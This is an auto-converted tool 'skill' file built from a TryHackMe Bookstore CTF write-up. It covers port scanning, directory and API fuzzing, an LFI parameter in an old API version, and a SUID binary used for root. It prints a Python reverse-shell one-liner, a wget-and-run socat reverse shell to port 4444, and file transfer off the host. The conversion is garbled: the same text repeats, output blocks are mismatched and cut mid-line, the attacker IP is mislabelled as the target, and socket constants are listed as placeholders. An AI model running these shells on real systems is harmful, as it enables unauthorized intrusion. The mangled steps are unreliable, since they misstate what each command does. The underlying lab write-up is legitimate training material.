---
id: challenge-bookstore-0a9fb8
name: Bookstore
description: Welcome to my another writeup! In this TryHackMe Bookstore room, you'll learn: directory enumeration, REST API fuzzing, reversing 64-bit LSB executable, and more! Without further ado, let's dive in.
category: web
triggers: [bookstore, lfi, tryhackme]
tools: [gobuster, ffuf, dirb, burpsuite, curl, wget, netcat, socat, python, strings, file]
artifacts: [.txt, .db, .json, .log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-60b7bbba5b47
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [ghidra]
---
# Bookstore

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-60b7bbba5b47.json` (`TECH-5356391EBCFF27B1`)
**Source validation:** `imported`

## When to use

- Bookstore
- lfi
- TryHackMe

## Steps

### 1. Background

A Beginner level box with basic web enumeration and REST API Fuzzing. Difficulty: Medium Overall difficulty for me: Medium Initial foothold: Easy Privilege escalation: Medium

**Expected:** Bookstore is a boot2root CTF machine that teaches a beginner penetration tester basic web enumeration and REST API Fuzzing. Several hints can be found when enumerating the services, the idea is to understand how a vulnerable API can be exploited, you can contact me on twitter @siddhantc_ for giving any feedback regarding the machine.

### 2. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 3 ports are opened: Open Ports | Service 22 | OpenSSH 7.6p1 Ubuntu 80 | Apache 2.4.29 ((Ubuntu)) 5000 | Werkzeug 0.14.1 (Python 3.6.9)

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# rustscan --ulimit 5000 -t 2000 --range=1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 440e60ab1e865b442851db3f9b122177 (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCs5RybjdxaxapwkXwbzqZqONeX4X8rYtfTsy7wey7ZeRNsl36qQWhTr

### 3. HTTP on Port 80

Adding a new domain to /etc/hosts: In the home page, we can see there is a login page: login.html: View-source: Let's enumerate hidden directories via gobuster! /assets/: The js directory sometimes will contain some juicy information: After checking other legit thrid-part JavaScript library, the api.js stood out: /assets/js/api.js: After reading this api.js file, we understand: The API URL is at bookstore.thm:5000 We can get some data at http://bookstore.thm:5000/api/v2/resources/books/random4 i Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# echo "$RHOSTS bookstore.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# gobuster dir -u http://bookstore.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 [...] /.htpasswd (Status: 403) [Size: 278] /.htaccess (Status: 403) [Size: 278] /assets (Status: 301) [Size: 315] [--> http://bookstore.thm/assets/] /favicon.ico (Status: 200) [Size: 15406] /images (Status: 301) [Size: 315] [--> http://bookstore.thm/images/] /javascript (Status: 301) [Size: 319] [--> http://bookstore.thm/javascript/] /server-status (Status: 403) [Size:

### 4. HTTP on Port 80 (command 2)

Adding a new domain to /etc/hosts: In the home page, we can see there is a login page: login.html: View-source: Let's enumerate hidden directories via gobuster! /assets/: The js directory sometimes will contain some juicy information: After checking other legit thrid-part JavaScript library, the api.js stood out: /assets/js/api.js: After reading this api.js file, we understand: The API URL is at bookstore.thm:5000 We can get some data at http://bookstore.thm:5000/api/v2/resources/books/random4 i Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# gobuster dir -u http://bookstore.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 [...] /.htpasswd (Status: 403) [Size: 278] /.htaccess (Status: 403) [Size: 278] /assets (Status: 301) [Size: 315] [--> http://bookstore.thm/assets/] /favicon.ico (Status: 200) [Size: 15406] /images (Status: 301) [Size: 315] [--> http://bookstore.thm/images/] /javascript (Status: 301) [Size: 319] [--> http://bookstore.thm/javascript/] /server-status (Status: 403) [Size:

### 5. HTTP on Port 80 (command 3)

Adding a new domain to /etc/hosts: In the home page, we can see there is a login page: login.html: View-source: Let's enumerate hidden directories via gobuster! /assets/: The js directory sometimes will contain some juicy information: After checking other legit thrid-part JavaScript library, the api.js stood out: /assets/js/api.js: After reading this api.js file, we understand: The API URL is at bookstore.thm:5000 We can get some data at http://bookstore.thm:5000/api/v2/resources/books/random4 i

```bash
function getAPIURL() {
var str = window.location.hostname;
str = str + ":5000"
return str;

    }

async function getUsers() {
    var u=getAPIURL();
    let url = 'http://' + u + '/api/v2/resources/books/random4';
    try {
        let res = await fetch(url);
	return await res.json();
    } catch (error) {
        console.log(error);
    }
}

async function renderUsers() {
    let users = await getUsers();
    let html = '';
    users.forEach(user => {
        let htmlSegment = `
	 	        Title : ${user.title} 
                        First Sentence :  
			${user.first_sentence}
                        Author: ${user.author}           
                `;

        html += htmlSegment;
   });
   
    let container = document.getElementById("respons");
    container.innerHTML = html;
}
renderUsers();
//the previous version of the api had a paramter which lead to local file inclusion vulnerability, glad we now have the new version which is secure.
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# gobuster dir -u http://bookstore.thm/ -w /usr/share/wordlists/dirb/big.txt -t 100 [...] /.htpasswd (Status: 403) [Size: 278] /.htaccess (Status: 403) [Size: 278] /assets (Status: 301) [Size: 315] [--> http://bookstore.thm/assets/] /favicon.ico (Status: 200) [Size: 15406] /images (Status: 301) [Size: 315] [--> http://bookstore.thm/images/] /javascript (Status: 301) [Size: 319] [--> http://bookstore.thm/javascript/] /server-status (Status: 403) [Size:

### 6. HTTP on Port 5000

Home page: gobuster: /console: This is the Werkzeug Debugger console, but it requires a PIN to interact with it... robots.txt /api: API routes: Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# curl http://bookstore.thm:5000/robots.txt User-agent: * Disallow: /api

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# gobuster dir -u http://bookstore.thm:5000/ -w /usr/share/wordlists/dirb/big.txt -t 100 [...] /api (Status: 200) [Size: 825] /console (Status: 200) [Size: 1985]

### 7. HTTP on Port 5000 (command 2)

Home page: gobuster: /console: This is the Werkzeug Debugger console, but it requires a PIN to interact with it... robots.txt /api: API routes:

```bash
/api/v2/resources/books/all (Retrieve all books and get the output in a json format)
/api/v2/resources/books/random4 (Retrieve 4 random records)
/api/v2/resources/books?id=1(Search by a specific parameter , id parameter)
/api/v2/resources/books?author=J.K. Rowling (Search by a specific parameter, this query will return all the books with author=J.K. Rowling)
/api/v2/resources/books?published=1993 (This query will return all the books published in the year 1993)
/api/v2/resources/books?author=J.K. Rowling&published=2003 (Search by a combination of 2 or more parameters)
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# gobuster dir -u http://bookstore.thm:5000/ -w /usr/share/wordlists/dirb/big.txt -t 100 [...] /api (Status: 200) [Size: 825] /console (Status: 200) [Size: 1985]

### 8. Initial Foothold

Armed with the above information, we can start to fuzz the API! Since we see a comment in http://bookstore.thm/assets/js/api.js, which reveals a vulnerability in the previous version, we can try to find the old version of it: Found the old API version: v1 Also, in http://bookstore.thm/assets/js/api.js, it said: the api had a paramter which lead to local file inclusion vulnerability. Let's fuzz the vulnerable GET parameter via ffuf! Hmm... The show GET parameter looks sussy. When we reach to this Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ffuf -w /usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt -u http://bookstore.thm:5000/api/FUZZ/resources/books/all -t 100 [...] v1 [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 208ms] v2 [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 209ms] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://bookstore.thm:5000

### 9. Initial Foothold (command 2)

Armed with the above information, we can start to fuzz the API! Since we see a comment in http://bookstore.thm/assets/js/api.js, which reveals a vulnerability in the previous version, we can try to find the old version of it: Found the old API version: v1 Also, in http://bookstore.thm/assets/js/api.js, it said: the api had a paramter which lead to local file inclusion vulnerability. Let's fuzz the vulnerable GET parameter via ffuf! Hmm... The show GET parameter looks sussy. When we reach to this

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ffuf -w /usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt -u http://bookstore.thm:5000/api/FUZZ/resources/books/all -t 100 [...] v1 [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 208ms] v2 [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 209ms] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://bookstore.thm:5000

### 10. Initial Foothold (command 3)

Armed with the above information, we can start to fuzz the API! Since we see a comment in http://bookstore.thm/assets/js/api.js, which reveals a vulnerability in the previous version, we can try to find the old version of it: Found the old API version: v1 Also, in http://bookstore.thm/assets/js/api.js, it said: the api had a paramter which lead to local file inclusion vulnerability. Let's fuzz the vulnerable GET parameter via ffuf! Hmm... The show GET parameter looks sussy. When we reach to this Documented artifact: ┌──(root🌸siunam)-[/opt/static-binaries/binaries/linux/x86_64] └─# python3 -m http.server 80 Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ... sid@bookstore:~$ wget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:4444 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444 2022/10/22 03:28:20 socat[38546] N opening character device "/dev/pts/2"

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ffuf -w /usr/share/seclists/Discovery/Web-Content/common-api-endpoints-mazen160.txt -u http://bookstore.thm:5000/api/FUZZ/resources/books/all -t 100 [...] v1 [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 208ms] v2 [Status: 200, Size: 17010, Words: 3749, Lines: 486, Duration: 209ms] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://bookstore.thm:5000

### 11. sid to root

In user sid home directory, we have something interesting: Let's look at the books.db first! We can open it via sqlite3! Nevermind, let's transfer this SQLite database file to our attacker machine! Enumerate the books.db database: Found table: books Found columns: id, published, author, title, first_sentence. Hmm... Nothing interesting, I thought it has some credentails in there. How about the try-harder file? It's an 64-bit LSB executable, has SUID sticky bit, and it's owned by root! Which we c Documented artifact: sid@bookstore:~$ sqlite3 books.db Command 'sqlite3' not found, but can be installed with: apt install sqlite3 Please ask your administrator.

**Expected:** sid@bookstore:~$ ls -lah [...] -rw-rw-r-- 1 sid sid 16K Oct 19 2020 books.db [...] -rwsrwsr-x 1 root sid 8.3K Oct 20 2020 try-harder [...] ... sid@bookstore:~$ file books.db books.db: SQLite 3.x database, last written using SQLite version 3033000 ... sid@bookstore:~$ strings try-harder [...] AWAVI AUATL []A\A]A^A_ What's The Magic Number?! /bin/bash -p Incorrect Try Harder [...] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ghidra ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# python3 t

### 12. sid to root (command 2)

In user sid home directory, we have something interesting: Let's look at the books.db first! We can open it via sqlite3! Nevermind, let's transfer this SQLite database file to our attacker machine! Enumerate the books.db database: Found table: books Found columns: id, published, author, title, first_sentence. Hmm... Nothing interesting, I thought it has some credentails in there. How about the try-harder file? It's an 64-bit LSB executable, has SUID sticky bit, and it's owned by root! Which we c Documented artifact: sid@bookstore:~$ python3 -m http.server 8000 Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# wget http://$RHOSTS:8000/books.db

**Expected:** sid@bookstore:~$ ls -lah [...] -rw-rw-r-- 1 sid sid 16K Oct 19 2020 books.db [...] -rwsrwsr-x 1 root sid 8.3K Oct 20 2020 try-harder [...] ... sid@bookstore:~$ file books.db books.db: SQLite 3.x database, last written using SQLite version 3033000 ... sid@bookstore:~$ strings try-harder [...] AWAVI AUATL []A\A]A^A_ What's The Magic Number?! /bin/bash -p Incorrect Try Harder [...] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# ghidra ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Bookstore] └─# python3 t

## Placeholders to review

`AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
